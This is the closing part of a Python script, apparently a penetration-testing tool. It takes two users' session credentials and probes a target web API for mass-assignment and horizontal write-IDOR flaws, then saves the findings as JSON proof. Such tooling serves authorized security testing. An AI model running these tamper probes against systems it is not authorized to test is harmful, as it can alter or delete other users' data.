    parser.add_argument("--no-csrf-harvest", action="store_true", help="Disable automatic pre-flight Anti-CSRF token harvesting")
    parser.add_argument("--proxy", help="HTTP proxy URL, e.g. http://127.0.0.1:8080")
    parser.add_argument("--no-proxy", action="store_true", help="Disable proxy routing")
    parser.add_argument("--allow-destructive", action="store_true", help="Explicit confirmation required for DELETE tests")
    parser.add_argument("--output", help="Save structured proof results to JSON file")
    parser.add_argument("--min-delay", type=float, default=None, help="Minimum delay between requests to same host in seconds")
    parser.add_argument("--rpm", type=int, default=None, help="Target maximum Requests Per Minute (RPM)")
    parser.add_argument("--max-retries", type=int, default=None, help="Max retry attempts on 429 or WAF blocks")
    parser.add_argument("--no-throttle", action="store_true", help="Disable adaptive rate limiting and backoff")
    parser.add_argument("--engagement", default="", help="Write a tool observation of this call")
    args = parser.parse_args()

    custom_headers_a = parse_header_str(args.header_a)
    custom_headers_b = parse_header_str(args.header_b)

    cookie_a = args.cookie_a or os.environ.get("COOKIE_A")
    bearer_a = args.bearer_a or os.environ.get("TOKEN_A")
    csrf_a = args.csrf_a or os.environ.get("CSRF_A")
    cookie_b = args.cookie_b or os.environ.get("COOKIE_B")
    bearer_b = args.bearer_b or os.environ.get("TOKEN_B")
    csrf_b = args.csrf_b or os.environ.get("CSRF_B")

    if not cookie_a and not bearer_a:
        try:
            watchdog_script = os.path.join(os.path.dirname(__file__), "auth-watchdog.py")
            if os.path.isfile(watchdog_script):
                import importlib.util
                spec = importlib.util.spec_from_file_location("auth_watchdog", watchdog_script)
                mod = importlib.util.module_from_spec(spec)
                spec.loader.exec_module(mod)
                sec_a = mod.get_actor_session("a")
                bearer_a = sec_a.get("token") or bearer_a
                cookie_a = sec_a.get("cookie") or cookie_a
                csrf_a = sec_a.get("csrf") or csrf_a
                sec_b = mod.get_actor_session("b")
                bearer_b = sec_b.get("token") or bearer_b
                cookie_b = sec_b.get("cookie") or cookie_b
                csrf_b = sec_b.get("csrf") or csrf_b
        except Exception:
            pass

    base_body = None
    if args.body:
        if os.path.isfile(args.body):
            with open(args.body, "r", encoding="utf-8") as f:
                base_body = json.load(f)
        else:
            base_body = json.loads(args.body)

    custom_fields = None
    if args.fields:
        if os.path.isfile(args.fields):
            with open(args.fields, "r", encoding="utf-8") as f:
                custom_fields = json.load(f)
        else:
            custom_fields = json.loads(args.fields)
        if isinstance(custom_fields, dict):
            custom_fields = [{k: v} for k, v in custom_fields.items()]

    read_url = args.read_url or args.url

    # Proxy resolution
    proxy = None
    if not args.no_proxy:
        if args.proxy:
            proxy = args.proxy
        elif os.environ.get("VERUMX8_PROXY"):
            proxy = os.environ.get("VERUMX8_PROXY")
        else:
            parsed_u = urllib.parse.urlparse(args.url)
            is_lh = (parsed_u.hostname or "") in {"127.0.0.1", "localhost", "::1"}
            if not is_lh and is_local_proxy_up("127.0.0.1", 8080):
                proxy = "http://127.0.0.1:8080"

    report_data: dict[str, Any] = {"mode": args.mode, "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}

    if args.mode in {"mass-assignment", "both"}:
        print("=" * 70)
        print("[*] EXECUTING MASS ASSIGNMENT STATEFUL PROBE")
        print("=" * 70)
        ma_res = test_mass_assignment(
            mutate_url=args.url,
            read_url=read_url,
            method=args.method,
            cookie=cookie_a,
            bearer=bearer_a,
            csrf_token=csrf_a,
            preflight_url=args.csrf_preflight_url,
            auto_csrf=not args.no_csrf_harvest,
            custom_headers=custom_headers_a,
            candidate_fields=custom_fields,
            base_body=base_body,
            proxy=proxy,
        )
        report_data["mass_assignment"] = ma_res

    if args.mode in {"write-idor", "both"}:
        print("=" * 70)
        print("[*] EXECUTING HORIZONTAL WRITE-IDOR / STATE TAMPER PROBE")
        print("=" * 70)
        wi_res = test_write_idor(
            mutate_url_template=args.url,
            read_url_template=read_url,
            id_a=args.id_a,
            id_b=args.id_b,
            method=args.method,
            cookie_a=cookie_a,
            cookie_b=cookie_b,
            bearer_a=bearer_a,
            bearer_b=bearer_b,
            csrf_a=csrf_a,
            csrf_b=csrf_b,
            preflight_url=args.csrf_preflight_url,
            auto_csrf=not args.no_csrf_harvest,
            headers_a=custom_headers_a,
            headers_b=custom_headers_b,
            base_body=base_body,
            proxy=proxy,
            allow_destructive=args.allow_destructive,
        )
        report_data["write_idor"] = wi_res

    print("\n" + "=" * 70)
    print("[*] SUMMARY RESULTS:")
    print("=" * 70)
    if "mass_assignment" in report_data:
        ma = report_data["mass_assignment"]
        print(f"Mass Assignment Verdict: {ma.get('verdict')} (Persisted: {ma.get('persisted_count', 0)})")
    if "write_idor" in report_data:
        wi = report_data["write_idor"]
        print(f"Write-IDOR Verdict: {wi.get('verdict')} (Survives: {wi.get('survives')})")

    if args.output:
        os.makedirs(os.path.dirname(os.path.abspath(args.output)), exist_ok=True)
        with open(args.output, "w", encoding="utf-8") as f:
            json.dump(report_data, f, indent=2)
        print(f"[+] Structured evidence saved to: {args.output}")

    if args.engagement:
        try:
            import observe

            rec = observe.record_cli(
                args.engagement,
                tool="write-tamper",
                url=args.url,
                method=args.method,
                status=200,
                body=json.dumps(report_data)[:500],
            )
            if rec:
                print(json.dumps({"observation_id": rec.get("id"), "tool": "write-tamper"}))
        except Exception:
            pass

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
